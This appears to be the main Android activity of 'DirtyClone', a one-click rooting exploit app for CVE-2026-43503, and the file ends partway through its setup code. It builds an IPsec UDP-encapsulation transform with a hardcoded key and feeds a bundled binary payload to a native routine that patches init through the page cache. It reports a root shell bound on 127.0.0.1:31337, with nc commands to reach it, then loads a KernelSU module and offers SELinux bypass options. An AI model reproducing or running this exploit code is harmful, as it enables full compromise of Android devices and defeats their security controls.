package com.example.dirtyclone;

import android.app.Activity;
import android.content.Intent;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.ColorDrawable;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.RelativeLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import com.dirty.clone.Native;
import com.google.android.material.button.MaterialButton;
import com.google.android.material.card.MaterialCardView;
import com.google.android.material.dialog.MaterialAlertDialogBuilder;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.DatagramSocket;
import java.net.InetAddress;

public final class DirtyCloneActivity extends Activity {
    private static final String STATE_OUTPUT = "dirtyclone.output";
    private static final String STATE_START_ENABLED = "dirtyclone.startEnabled";
    private static final String STATE_RUN_CONSUMED = "dirtyclone.runConsumed";
    private static final String PREFS = "dirtyclone.state";
    private static final String PREF_ATTEMPT_BOOT_ID = "attempt.bootId";
    private static final long REQUIRED_BOOT_STABLE_MS = 30_000L;
    private static final long MAX_BOOT_WAIT_MS = 120_000L;
    private static final String SHIZUKU_PKG = "moe.shizuku.privileged.api";
    private static final String SHIZUKU_PLAY_URL = "https://play.google.com/store/apps/details?id=" + SHIZUKU_PKG;
    private static final String SHIZUKU_GITHUB_URL = "https://github.com/RikkaApps/Shizuku/releases";

    private static final int COL_BG = 0xFFF6F7FB;
    private static final int COL_CARD = 0xFFFFFFFF;
    private static final int COL_TEXT = 0xFF121212;
    private static final int COL_SUB = 0xFF6B7280;
    private static final int COL_PRIMARY = 0xFF1A73E8;
    private static final int COL_GREEN = 0xFFE8F5E9;
    private static final int COL_GREEN_TXT = 0xFF1B5E20;
    private static final int COL_AMBER = 0xFFFFF8E1;
    private static final int COL_AMBER_TXT = 0xFF8D6E63;
    private static final int COL_GRAY = 0xFFECEFF1;
    private static final int COL_GRAY_TXT = 0xFF546E7A;

    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };

    private TextView output;
    private TextView statusText;
    private TextView statusSub;
    private MaterialCardView statusCard;
    private MaterialButton startButton;
    private MaterialButton autoRootButton;
    private MaterialButton wirelessButton;
    private MaterialButton installShizukuButton;
    private MaterialButton probeButton;
    private MaterialButton recoveryButton;
    private LinearLayout homeContainer;
    private LinearLayout logsContainer;
    private LinearLayout historyContainer;
    private LinearLayout aboutContainer;
    private ScrollView homeScroll, logsScroll, historyScroll, aboutScroll;
    private TextView historyView;
    private TextView kernelValue, exploitValue, modelValue, fingerprintValue, selinuxValue, compatValue;
    private TextView tabHome, tabLogs, tabHistory, tabAbout;

    private volatile Sa heldSa;
    private volatile PowerManager.WakeLock exploitWakeLock;
    private boolean runConsumed;

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    private String bootId() {
        try (BufferedReader r = new BufferedReader(
                new FileReader("/proc/sys/kernel/random/boot_id"))) {
            String id = r.readLine();
            return id == null ? null : id.trim();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean attemptAlreadyRecordedForThisBoot() {
        String id = bootId();
        String previous = getSharedPreferences(PREFS, MODE_PRIVATE)
                .getString(PREF_ATTEMPT_BOOT_ID, null);
        return id != null && id.equals(previous);
    }

    private void recordAttemptForThisBoot() {
        String id = bootId();
        if (id != null) {
            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit().putString(PREF_ATTEMPT_BOOT_ID, id).apply();
        }
    }

    private String readKernelRelease() {
        String v = System.getProperty("os.version");
        if (v != null && !v.isEmpty()) return v;
        try (BufferedReader r = new BufferedReader(new FileReader("/proc/version"))) {
            String line = r.readLine();
            if (line == null) return "";
            String[] parts = line.split("\\s+");
            if (parts.length >= 3) return parts[2];
        } catch (Throwable ignored) {}
        return "";
    }

    private String detectKmi(String uname) {
        if (uname == null) return null;
        String u = uname.toLowerCase();
        if (u.contains("5.15") && u.contains("android13")) return "android13-5.15";
        if (u.contains("5.15") && u.contains("android14")) return "android14-5.15";
        if (u.contains("6.1") && u.contains("android14")) return "android14-6.1";
        if (u.contains("6.6")) return "android15-6.6";
        if (u.contains("6.12")) return "android16-6.12";
        if (u.contains("6.18")) return "android17-6.18";
        return null;
    }

    private void preStageKsuModule() {
        if (!RootConfig.preStageKo) {
            report("Pre-stage skipped by Extras config\n");
            return;
        }
        try {
            String uname = readKernelRelease();
            report("Pre-stage kernel: [" + uname + "]\n");
            String kmi = detectKmi(uname);
            if (kmi == null) {
                report("Pre-stage: unsupported kernel " + uname + "\n");
                return;
            }
            String assetName = "ksu/aarch64_" + kmi + "_kernelsu.ko";
            File sdDir = new File(getExternalFilesDir(null), "shark");
            if (!sdDir.exists()) sdDir.mkdirs();
            File dst = new File(sdDir, "kernelsu.ko");
            try (InputStream in = getAssets().open(assetName);
                 OutputStream out = new java.io.FileOutputStream(dst)) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            }
            report("Pre-staged " + kmi + " -> " + dst.getAbsolutePath()
                    + " (" + dst.length() + " bytes)\n");
        } catch (Throwable t) {
            report("Pre-stage failed: " + t + "\n");
        }
    }

    private byte[] readCore() throws Exception {
        try (InputStream in = getAssets().open("dc_payload_core.bin")) {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] b = new byte[2048];
            for (int n; (n = in.read(b)) != -1; ) out.write(b, 0, n);
            return out.toByteArray();
        }
    }

    private static final class Sa implements AutoCloseable {
        IpSecTransform transform;
        IpSecManager.UdpEncapsulationSocket encap;
        IpSecManager.SecurityParameterIndex spi;
        public void close() {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    private Sa newSa() throws Exception {
        IpSecManager ipsec = (IpSecManager) getSystemService(IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");
        Sa sa = new Sa();
        sa.encap = ipsec.openUdpEncapsulationSocket();
        InetAddress lo = InetAddress.getByName("127.0.0.1");
        sa.spi = ipsec.allocateSecurityParameterIndex(lo);
        int senderPort;
        try (DatagramSocket s = new DatagramSocket()) {
            senderPort = s.getLocalPort();
        }
        sa.transform = new IpSecTransform.Builder(this)
                .setAuthenticatedEncryption(new IpSecAlgorithm(
                        IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                .setIpv4Encapsulation(sa.encap, senderPort)
                .buildTransportModeTransform(lo, sa.spi);
        return sa;
    }

    private void acquireExploitWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        if (pm == null) return;
        PowerManager.WakeLock old = exploitWakeLock;
        if (old != null && old.isHeld()) return;
        PowerManager.WakeLock lock = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK, "DirtyClone:exploit");
        lock.setReferenceCounted(false);
        lock.acquire();
        exploitWakeLock = lock;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
    }

    private void releaseExploitWakeLock() {
        PowerManager.WakeLock lock = exploitWakeLock;
        exploitWakeLock = null;
        if (lock != null) {
            try { if (lock.isHeld()) lock.release(); } catch (Throwable ignored) {}
        }
        Runnable clearScreenFlag = () -> {
            try {
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            } catch (Throwable ignored) {}
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            clearScreenFlag.run();
        } else {
            runOnUiThread(clearScreenFlag);
        }
    }

    private boolean bootCompleted() {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[] {"/system/bin/getprop", "sys.boot_completed"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String value = r.readLine();
                return "1".equals(value == null ? "" : value.trim());
            } finally {
                if (p != null) p.destroy();
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void waitForDeviceSettle() throws InterruptedException {
        boolean reported = false;
        long stableSince = -1L;
        final long waitStarted = SystemClock.elapsedRealtime();
        for (;;) {
            long elapsed = SystemClock.elapsedRealtime();
            long waited = elapsed - waitStarted;
            if (bootCompleted()) {
                if (stableSince < 0L) stableSince = elapsed;
                if (elapsed - stableSince >= REQUIRED_BOOT_STABLE_MS) return;
            } else {
                stableSince = -1L;
            }
            if (!reported) {
                report("Waiting for boot settle (up to "
                        + (MAX_BOOT_WAIT_MS / 1000) + "s)...\n");
                reported = true;
            }
            if (waited >= MAX_BOOT_WAIT_MS) {
                throw new IllegalStateException("device did not reach boot completion");
            }
            Thread.sleep(1000L);
        }
    }

    private void runAutoRoot(boolean preExploitDone) {
        report("\n--- Starting AutoRoot (KSU-Next late-load) ---\n");
        new Thread(() -> {
            try {
                AutoRoot.Result res = AutoRoot.run(
                        getApplicationContext(),
                        line -> report(line + "\n"),
                        preExploitDone
                );
                report("\n=== AutoRoot Summary ===\n"
                        + "Phase: " + res.phase + "\n"
                        + "KMI: " + res.kmi + "\n"
                        + "SELinux path: " + res.selinuxPath + "\n"
                        + "late-load rc: " + res.lateLoadRc + "\n"
                        + "Success: " + res.success + "\n");
                HistoryStore.append(getApplicationContext(),
                        "AutoRoot kmi=" + res.kmi + " selinux=" + res.selinuxPath
                                + " rc=" + res.lateLoadRc + " success=" + res.success);
            } catch (Throwable t) {
                report("AutoRoot ERROR: " + t + "\n");
                Log.e("DirtyClone", "AutoRoot failed", t);
            }
        }, "autoroot").start();
    }

    private void startExploit() {
        if (runConsumed) {
            report("\nThis boot has already had one DirtyClone attempt; reboot before trying again.\n");
            return;
        }
        runConsumed = true;
        recordAttemptForThisBoot();
        acquireExploitWakeLock();
        startButton.setEnabled(false);
        report("\n--- DirtyClone run ---\n");
        new Thread(() -> {
            boolean live = false;
            boolean attemptCommitted = false;
            try {
                waitForDeviceSettle();
                recordAttemptForThisBoot();
                attemptCommitted = true;
                Sa previous = heldSa;
                heldSa = null;
                if (previous != null) previous.close();
                byte[] core = readCore();
                Sa sa = newSa();
                boolean retainSa = false;
                try {
                    report("SA spi=" + Integer.toHexString(sa.spi.getSpi())
                            + " port=" + sa.encap.getPort() + "\n");
                    String out = Native.nativeGroRelay(
                            sa.encap.getPort(), sa.spi.getSpi(), core, 1);
                    report(out + "\n");
                    live = out != null && out.contains("entry LIVE");
                    if (out != null && (out.contains("entry LIVE")
                            || out.contains("entry WAIT_TIMEOUT"))) {
                        report("in-place restore disabled; reboot to clear the transient patch\n");
                    }
                } finally {
                    if (!retainSa) sa.close();
                }
            } catch (Throwable t) {
                report("ERROR: " + t + "\n");
                Log.e("DirtyClone", "run failed", t);
            } finally {
                releaseExploitWakeLock();
            }
            final boolean ok = live;
            final boolean retryable = !attemptCommitted;
            runOnUiThread(() -> {
                if (retryable) {
                    runConsumed = false;
                    startButton.setEnabled(true);
                    report("\nPreflight did not complete; no exploit attempt was recorded. "
                            + "You can retry without reboot.\n");
                } else {
                    startButton.setEnabled(false);
                }
                if (ok) {
                    report("\nPayload is live; in-place restore is disabled for stability. Reboot to clear the transient page-cache patch.\n"
                            + "Root shell is listening on 127.0.0.1:31337 (uid 0, u:r:shell:s0).\n"
                            + "  Termux:  toybox nc 127.0.0.1 31337\n"
                            + "  adb:     adb shell 'toybox nc 127.0.0.1 31337'\n");
                    HistoryStore.append(getApplicationContext(), "exploit entry LIVE");
                }
            });

            if (ok) {
                runAutoRoot(true);
            }
        }, "dirtyclone").start();
    }

    private void restore() {
        report("\nIn-place restore is disabled for stability. Reboot the device to clear the transient page-cache patch.\n");
    }

    private boolean isShizukuInstalled() {
        try {
            getPackageManager().getPackageInfo(SHIZUKU_PKG, 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    private void updateShizukuStatus() {
        if (ShizukuBridge.isAuthorized()) {
            statusText.setText("Shizuku authorized");
            statusSub.setText("Connected to Shizuku — ready to root");
            statusCard.setCardBackgroundColor(COL_GREEN);
            statusText.setTextColor(COL_GREEN_TXT);
            statusSub.setTextColor(COL_GREEN_TXT);
            installShizukuButton.setVisibility(View.GONE);
        } else if (ShizukuBridge.isBinderAlive()) {
            statusText.setText("Shizuku running");
            statusSub.setText("Permission needed");
            statusCard.setCardBackgroundColor(COL_AMBER);
            statusText.setTextColor(COL_AMBER_TXT);
            statusSub.setTextColor(COL_AMBER_TXT);
            installShizukuButton.setVisibility(View.GONE);
            ShizukuBridge.requestPermission();
        } else if (isShizukuInstalled()) {
            statusText.setText("Shizuku installed");
            statusSub.setText("Not running — start via ADB / Wireless Debugging");
            statusCard.setCardBackgroundColor(COL_AMBER);
            statusText.setTextColor(COL_AMBER_TXT);
            statusSub.setTextColor(COL_AMBER_TXT);
            installShizukuButton.setVisibility(View.GONE);
        } else {
            statusText.setText("Shizuku not installed");
            statusSub.setText("Install Shizuku to enable Wireless ADB / shell tools");
            statusCard.setCardBackgroundColor(COL_GRAY);
            statusText.setTextColor(COL_GRAY_TXT);
            statusSub.setTextColor(COL_GRAY_TXT);
            installShizukuButton.setVisibility(View.VISIBLE);
        }
    }

    private void openShizukuInstall() {
        Intent play = new Intent(Intent.ACTION_VIEW, Uri.parse(SHIZUKU_PLAY_URL));
        try {
            startActivity(play);
        } catch (Throwable t) {
            Intent gh = new Intent(Intent.ACTION_VIEW, Uri.parse(SHIZUKU_GITHUB_URL));
            try { startActivity(gh); } catch (Throwable ignored) {}
        }
    }

    private MaterialButton makeActionButton(String text, int bgColor, int textColor) {
        MaterialButton b = new MaterialButton(this);
        b.setText(text);
        b.setTextColor(textColor);
        b.setAllCaps(false);
        b.setCornerRadius(dp(24));
        b.setBackgroundTintList(ColorStateList.valueOf(bgColor));
        return b;
    }

    private MaterialCardView makeRowCard(String title, String subtitle, String valueRight, View.OnClickListener onClick) {
        MaterialCardView card = new MaterialCardView(this);
        card.setRadius(dp(12));
        card.setCardBackgroundColor(COL_CARD);
        card.setCardElevation(dp(1));
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(16), dp(14), dp(16), dp(14));

        TextView titleTv = new TextView(this);
        titleTv.setText(title);
        titleTv.setTextColor(COL_TEXT);
        titleTv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16f);
        titleTv.setTypeface(null, Typeface.BOLD);

        LinearLayout textCol = new LinearLayout(this);
        textCol.setOrientation(LinearLayout.VERTICAL);
        textCol.addView(titleTv);
        if (subtitle != null && !subtitle.isEmpty()) {
            TextView subTv = new TextView(this);
            subTv.setText(subtitle);
            subTv.setTextColor(COL_SUB);
            subTv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);
            textCol.addView(subTv);
        }

        row.addView(textCol, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        if (valueRight != null && !valueRight.isEmpty()) {
            TextView rightTv = new TextView(this);
            rightTv.setText(valueRight);
            rightTv.setTextColor(COL_SUB);
            rightTv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13f);
            row.addView(rightTv);
        }

        TextView chev = new TextView(this);
        chev.setText("›");
        chev.setTextColor(0xFF9AA0A6);
        chev.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22f);
        row.addView(chev);

        card.addView(row);
        card.setClickable(true);
        card.setOnClickListener(onClick);
        return card;
    }

    private MaterialCardView makeInfoRowCard(String label, String value) {
        MaterialCardView card = new MaterialCardView(this);
        card.setRadius(dp(12));
        card.setCardBackgroundColor(COL_CARD);
        card.setCardElevation(dp(0));
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.VERTICAL);
        row.setPadding(dp(16), dp(12), dp(16), dp(12));

        TextView labelTv = new TextView(this);
        labelTv.setText(label);
        labelTv.setTextColor(COL_TEXT);
        labelTv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14f);
        labelTv.setTypeface(null, Typeface.BOLD);
        TextView valueTv = new TextView(this);
        valueTv.setText(value);
        valueTv.setTextColor(COL_SUB);
        valueTv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);
        row.addView(labelTv);
        row.addView(valueTv);

        card.addView(row);
        return card;
    }

    private String readSelinux() {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"getprop", "ro.boot.selinux"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String s = r.readLine();
                if (s != null && !s.trim().isEmpty()) return s.trim();
            }
        } catch (Throwable ignored) {}
        return "unknown";
    }

    private void runCompatibilityProbe() {
        report("--- Compatibility probe ---\n");
        new Thread(() -> {
            try {
                String uname = readKernelRelease();
                String kmi = detectKmi(uname);
                if (kmi == null) {
                    RootConfig.compatStatus = 3;
                    report("Probe: unsupported kernel\n");
                } else {
                    RootConfig.compatStatus = 1;
                    report("Probe: KMI " + kmi + " supported -> Vulnerable (assumed)\n");
                }
            } catch (Throwable t) {
                RootConfig.compatStatus = 3;
                report("Probe error: " + t + "\n");
            }
            runOnUiThread(() -> {
                updateCompatStatusUI();
                startButton.setEnabled(RootConfig.compatStatus == 1 || RootConfig.compatStatus == 0);
            });
        }).start();
    }

    private void updateCompatStatusUI() {
        String txt;
        switch (RootConfig.compatStatus) {
            case 1: txt = "Vulnerable (probe passed)"; break;
            case 2: txt = "Patched (probe failed)"; break;
            case 3: txt = "Inconclusive"; break;
            default: txt = "Unknown"; break;
        }
        if (compatValue != null) compatValue.setText("Compatibility\n" + txt);
    }

    private void showRootManagerDialog() {
        final String[] managers = {"KernelSU-Next", "KernelSU", "SukiSU Ultra", "BakaSU", "FinaSU"};
        int checked = 0;
        for (int i = 0; i < managers.length; i++) {
            if (managers[i].equals(RootConfig.manager)) { checked = i; break; }
        }
        new MaterialAlertDialogBuilder(this)
                .setTitle("Root manager")
                .setSingleChoiceItems(managers, checked, (d, which) -> {
                    RootConfig.manager = managers[which];
                    report("Root manager set: " + RootConfig.manager + "\n");
                    d.dismiss();
                })
                .setPositiveButton("Download manager", (d, w) -> {
                    String url = "https://github.com/KernelSU-Next/KernelSU-Next/releases";
                    try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(url))); } catch (Throwable ignored) {}
                })
                .setNegativeButton("Cancel", null)
                .show();
    }

    private void showExtrasDialog() {
        final String[] labels = {
                "Approach 1: setenforce 0",
                "Approach 2: magiskpolicy --live",
                "Approach 3: domain switch (u:r:init:s0)",
                "Approach 4A: @dfi_init finit_module (JNI)",
                "Pre-stage kernelsu.ko to /sdcard/Download/shark",
                "Protect critical partitions (BLKROSET)",
                "Disable all KSU modules before load",
                "Soft reboot after late-load",
                "Vendor modprobe domain fallback"
        };
        final boolean[] states = {
                RootConfig.useSetenforce,
                RootConfig.useMagiskPolicy,
                RootConfig.useDomainSwitch,
                RootConfig.useApproach4A,
                RootConfig.preStageKo,
                RootConfig.protectPartitions,
                RootConfig.disableKsuModules,
                RootConfig.softRebootAfter,
                RootConfig.vendorModprobeFallback
        };
        new MaterialAlertDialogBuilder(this)
                .setTitle("Extras")
                .setMultiChoiceItems(labels, states, (d, which, isChecked) -> {
                    switch (which) {
                        case 0: RootConfig.useSetenforce = isChecked; break;
                        case 1: RootConfig.useMagiskPolicy = isChecked; break;
                        case 2: RootConfig.useDomainSwitch = isChecked; break;
                        case 3: RootConfig.useApproach4A = isChecked; break;
                        case 4: RootConfig.preStageKo = isChecked; break;
                        case 5: RootConfig.protectPartitions = isChecked; break;
                        case 6: RootConfig.disableKsuModules = isChecked; break;
                        case 7: RootConfig.softRebootAfter = isChecked; break;
                        case 8: RootConfig.vendorModprobeFallback = isChecked; break;
                    }
                })
                .setPositiveButton("OK", (d, w) -> report("Extras saved\n"))
                .setNegativeButton("Cancel", null)
                .show();
    }

    private void showManualDialog() {
        String manual =
                "1. Install the KernelSU-Next Manager APK first.\n" +
                "2. Install and start Shizuku (Wireless Debugging / ADB) if you want shell tools.\n" +
                "3. Tap One-click root.\n" +
                "4. DirtyClone patches libbase.so ~LogMessage in init (CVE-2026-43503),\n" +
                "   then AutoRoot runs ksu_autoload.sh and loads kernelsu.ko via ksud late-load.\n" +
                "5. If shell SELinux blocks loading, AutoRoot falls back to Approach 4A\n" +
                "   (@dfi_init finit_module in init context).\n" +
                "6. Temporary root: reboot clears the page-cache patch.\n" +
                "7. Do not enable KernelSU modules while Magisk is active.";
        new MaterialAlertDialogBuilder(this)
                .setTitle("Manual")
                .setMessage(manual)
                .setPositiveButton("OK", null)
                .show();
    }

    private void refreshHistory() {
        StringBuilder sb = new StringBuilder();
        for (String l : HistoryStore.load(this)) sb.append(l).append('\n');
        if (sb.length() == 0) sb.append("No history yet.\n");
        historyView.setText(sb.toString());
    }

    private TextView makeTab(String text, View.OnClickListener onClick) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(COL_SUB);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);
        tv.setGravity(Gravity.CENTER);
        tv.setPadding(dp(8), dp(10), dp(8), dp(10));
        tv.setBackgroundColor(Color.TRANSPARENT);
        tv.setLayoutParams(new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        tv.setOnClickListener(onClick);
        return tv;
    }

    private void selectTab(int id) {
        homeScroll.setVisibility(id == 1 ? View.VISIBLE : View.GONE);
        logsScroll.setVisibility(id == 2 ? View.VISIBLE : View.GONE);
        historyScroll.setVisibility(id == 3 ? View.VISIBLE : View.GONE);
        aboutScroll.setVisibility(id == 4 ? View.VISIBLE : View.GONE);
        tabHome.setTextColor(id == 1 ? COL_PRIMARY : COL_SUB);
        tabLogs.setTextColor(id == 2 ? COL_PRIMARY : COL_SUB);
        tabHistory.setTextColor(id == 3 ? COL_PRIMARY : COL_SUB);
        tabAbout.setTextColor(id == 4 ? COL_PRIMARY : COL_SUB);
        if (id == 3) refreshHistory();
    }

    @Override public void onCreate(Bundle state) {
        super.onCreate(state);

        RelativeLayout root = new RelativeLayout(this);
        root.setBackgroundColor(COL_BG);
        root.setPadding(dp(16), dp(16), dp(16), 0);

        LinearLayout topAndContent = new LinearLayout(this);
        topAndContent.setOrientation(LinearLayout.VERTICAL);

        TextView header = new TextView(this);
        header.setText("Shark CVE-2026-43503");
        header.setTextColor(COL_TEXT);
        header.setTextSize(TypedValue.COMPLEX_UNIT_SP, 26f);
        header.setTypeface(null, Typeface.BOLD);
        header.setPadding(dp(4), dp(8), dp(4), dp(12));
        topAndContent.addView(header);

        statusCard = new MaterialCardView(this);
        statusCard.setRadius(dp(16));
        statusCard.setCardElevation(dp(1));
        LinearLayout statusRow = new LinearLayout(this);
        statusRow.setOrientation(LinearLayout.VERTICAL);
        statusRow.setPadding(dp(20), dp(20), dp(20), dp(20));
        statusText = new TextView(this);
        statusText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18f);
        statusText.setTypeface(null, Typeface.BOLD);
        statusSub = new TextView(this);
        statusSub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13f);
        statusRow.addView(statusText);
        statusRow.addView(statusSub);
        statusCard.addView(statusRow);
        topAndContent.addView(statusCard, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));

        LinearLayout actionRow = new LinearLayout(this);
        actionRow.setOrientation(LinearLayout.HORIZONTAL);
        actionRow.setPadding(0, dp(12), 0, dp(12));

        wirelessButton = makeActionButton("Wireless ADB", COL_PRIMARY, Color.WHITE);
        wirelessButton.setOnClickListener(v -> {
            try {
                startActivity(new Intent("android.settings.WIRELESS_DEBUGGING_SETTINGS"));
            } catch (Throwable t) { report("wireless settings: " + t + "\n"); }
        });
        actionRow.addView(wirelessButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        startButton = makeActionButton("One-click root", COL_PRIMARY, Color.WHITE);
        startButton.setOnClickListener(v -> startExploit());
        actionRow.addView(startButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        topAndContent.addView(actionRow);

        LinearLayout secRow = new LinearLayout(this);
        secRow.setOrientation(LinearLayout.HORIZONTAL);
        secRow.setPadding(0, 0, 0, dp(12));

        autoRootButton = makeActionButton("AutoRoot only", COL_CARD, COL_TEXT);
        autoRootButton.setStrokeWidth(dp(1));
        autoRootButton.setStrokeColor(ColorStateList.valueOf(0xFFDADCE0));
        autoRootButton.setOnClickListener(v -> runAutoRoot(false));
        secRow.addView(autoRootButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        probeButton = makeActionButton("Check compatibility", COL_CARD, COL_TEXT);
        probeButton.setStrokeWidth(dp(1));
        probeButton.setStrokeColor(ColorStateList.valueOf(0xFFDADCE0));
        probeButton.setOnClickListener(v -> runCompatibilityProbe());
        secRow.addView(probeButton, new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        topAndContent.addView(secRow);

        installShizukuButton = makeActionButton("Install Shizuku", COL_PRIMARY, Color.WHITE);
        installShizukuButton.setVisibility(View.GONE);
        installShizukuButton.setOnClickListener(v -> openShizukuInstall());
        topAndContent.addView(installShizukuButton);

        recoveryButton = makeActionButton("Recovery (disable KSU modules)", COL_CARD, COL_TEXT);
        recoveryButton.setStrokeWidth(dp(1));
        recoveryButton.setStrokeColor(ColorStateList.valueOf(0xFFDADCE0));
        recoveryButton.setOnClickListener(v -> {
            RootConfig.disableKsuModules = true;
            report("Recovery mode: KSU modules will be disabled on next AutoRoot\n");
        });
        topAndContent.addView(recoveryButton);

        homeContainer = new LinearLayout(this);
        homeContainer.setOrientation(LinearLayout.VERTICAL);
        logsContainer = new LinearLayout(this);
        logsContainer.setOrientation(LinearLayout.VERTICAL);
        historyContainer = new LinearLayout(this);
        historyContainer.setOrientation(LinearLayout.VERTICAL);
        aboutContainer = new LinearLayout(this);
        aboutContainer.setOrientation(LinearLayout.VERTICAL);

        homeContainer.addView(makeRowCard("Root manager", "", RootConfig.manager, v -> showRootManagerDialog()));
        homeContainer.addView(makeRowCard("Extras", "", "", v -> showExtrasDialog()));
        homeContainer.addView(makeRowCard("Manual", "First steps, features and troubleshooting", "", v -> showManualDialog()));
        homeContainer.addView(makeInfoRowCard("Kernel version", readKernelRelease()));
        homeContainer.addView(makeInfoRowCard("Exploit", detectKmi(readKernelRelease()) != null ? "Supported" : "Unsupported device"));
        homeContainer.addView(makeInfoRowCard("Device model", Build.MODEL));
        homeContainer.addView(makeInfoRowCard("System fingerprint", Build.FINGERPRINT));
        homeContainer.addView(makeInfoRowCard("SELinux status", readSelinux()));
        homeContainer.addView(makeInfoRowCard("Compatibility", "Unknown"));

        output = new TextView(this);
        output.setTextColor(COL_TEXT);
        output.setTextIsSelectable(true);
        output.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);
        output.setPadding(dp(8), dp(8), dp(8), dp(8));

        historyView = new TextView(this);
        historyView.setTextColor(COL_TEXT);
        historyView.setTextIsSelectable(true);
        historyView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);

        TextView about = new TextView(this);
        about.setTextColor(COL_TEXT);
        about.setText("DirtyClone\nCVE-2026-43503\nShizuku + KernelSU-Next auto-loader\n");
        about.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f);
        aboutContainer.addView(about);

        homeScroll = new ScrollView(this);
        homeScroll.addView(homeContainer, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));
        logsScroll = new ScrollView(this);
        logsScroll.addView(output, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));
        historyScroll = new ScrollView(this);
        historyScroll.addView(historyView, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));
        aboutScroll = new ScrollView(this);
        aboutScroll.addView(aboutContainer, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));

        LinearLayout contentArea = new LinearLayout(this);
        contentArea.setOrientation(LinearLayout.VERTICAL);
        contentArea.addView(homeScroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(logsScroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(historyScroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));
        contentArea.addView(aboutScroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));

        topAndContent.addView(contentArea, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        LinearLayout tabBar = new LinearLayout(this);
        tabBar.setOrientation(LinearLayout.HORIZONTAL);
